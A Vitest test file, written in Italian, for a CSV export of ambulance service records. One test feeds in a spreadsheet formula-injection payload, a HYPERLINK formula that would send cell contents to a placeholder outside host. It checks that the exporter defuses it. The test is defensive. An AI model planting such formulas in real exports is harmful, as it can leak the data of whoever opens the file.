import { describe, expect, it } from 'vitest'
import { TIPO, type CampoServizio } from '../dati/campi'
import { serviziInCsv, type RigaServizioCsv } from './esportazioni'

// Stessi casi di test/utils/servizi_csv_test.dart della versione Flutter.

const campo = (c: Partial<CampoServizio> & Pick<CampoServizio, 'id' | 'nome' | 'tipo'>): CampoServizio => ({
  opzioni: [],
  visibile: true,
  ordine: 0,
  ...c,
})
const campi = [
  campo({ id: 'sesso_eta', nome: 'Sesso ed età', tipo: TIPO.sessoEta, opzioni: [{ id: 'm', nome: 'M' }, { id: 'f', nome: 'F' }] }),
  campo({ id: 'colore_invio', nome: 'Colore invio', tipo: TIPO.colori, opzioni: [{ id: 'giallo', nome: 'Giallo', colore: '#FDD835' }] }),
  campo({ id: 'note', nome: 'Note paziente', tipo: TIPO.testo }),
]
const riga = (r: Partial<RigaServizioCsv>): RigaServizioCsv => ({
  data: '2026-11-10',
  numeroTurno: null,
  associazione: null,
  tipologie: '',
  orario: null,
  numeroServizio: 1,
  codiceChiamata: null,
  codiceUscita: null,
  ospedale: null,
  citta: null,
  descrizione: null,
  campi: {},
  ...r,
})

describe('serviziInCsv', () => {
  it('intestazione, BOM, separatore e una riga per servizio', () => {
    const csv = serviziInCsv(
      [
        riga({
          numeroTurno: 12,
          associazione: 'Croce Verde',
          tipologie: 'H12 mattina',
          orario: '12:00 - 18:00',
          codiceChiamata: 'GIALLO',
          codiceUscita: 'VERDE',
          ospedale: 'Ospedale Civile',
          citta: 'Brescia',
          descrizione: 'Caduta in casa',
          campi: { sesso_eta: { sesso: 'f', eta: 37.5 }, colore_invio: 'giallo' },
        }),
      ],
      campi,
    )
    expect(csv.startsWith('﻿')).toBe(true)
    const righe = csv.slice(1).split('\r\n')
    expect(righe.at(-1)).toBe('')
    expect(righe[0]).toBe(
      'Data;Turno n.;Associazione;Tipologia;Orario turno;Servizio n.;Codice chiamata;Codice uscita;Ospedale;Città;Descrizione;Sesso;Età;Colore invio;Note paziente',
    )
    expect(righe[1]).toBe(
      '10/11/2026;12;Croce Verde;H12 mattina;12:00 - 18:00;1;GIALLO;VERDE;Ospedale Civile;Brescia;Caduta in casa;F;37,5;Giallo;',
    )
  })

  it('virgolette per separatori, virgolette e a capo; valori non validi vuoti', () => {
    const csv = serviziInCsv(
      [
        riga({
          data: '2026-11-11',
          numeroServizio: 2,
          descrizione: 'Prima riga\nseconda; con "virgolette"',
          campi: { sesso_eta: { eta: 7 }, colore_invio: 'rosso', note: 'a;b' },
        }),
      ],
      campi,
    )
    expect(csv.slice(1).split('\r\n')[1]).toBe('11/11/2026;;;;;2;;;;;"Prima riga\nseconda; con ""virgolette""";;7;;"a;b"')
  })

  it('neutralizza le formule di Excel ma lascia i numeri negativi', () => {
    const csv = serviziInCsv(
      [riga({ descrizione: '=HYPERLINK("https://x.example/?"&A1;"clic")', campi: { note: '@SUM(1)' }, ospedale: '-5' })],
      campi,
    )
    const celle = csv.slice(1).split('\r\n')[1]
    expect(celle).toContain(`"'=HYPERLINK(""https://x.example/?""&A1;""clic"")"`)
    expect(celle).toContain("'@SUM(1)")
    expect(celle).toContain(';-5;')
  })

  it('tabella orari: una colonna per riga dell’elenco', () => {
    const tabella = campo({
      id: 'orari',
      nome: 'Orari',
      tipo: TIPO.tabellaOrari,
      opzioni: [{ id: 'ch', nome: 'Chiamata' }, { id: 'ar', nome: 'Arrivo' }],
    })
    const csv = serviziInCsv([riga({ campi: { orari: { ar: '10:05' } } })], [tabella])
    const righe = csv.slice(1).split('\r\n')
    expect(righe[0].endsWith(';Orari - Chiamata;Orari - Arrivo')).toBe(true)
    expect(righe[1].endsWith(';;10:05')).toBe(true)
  })
})
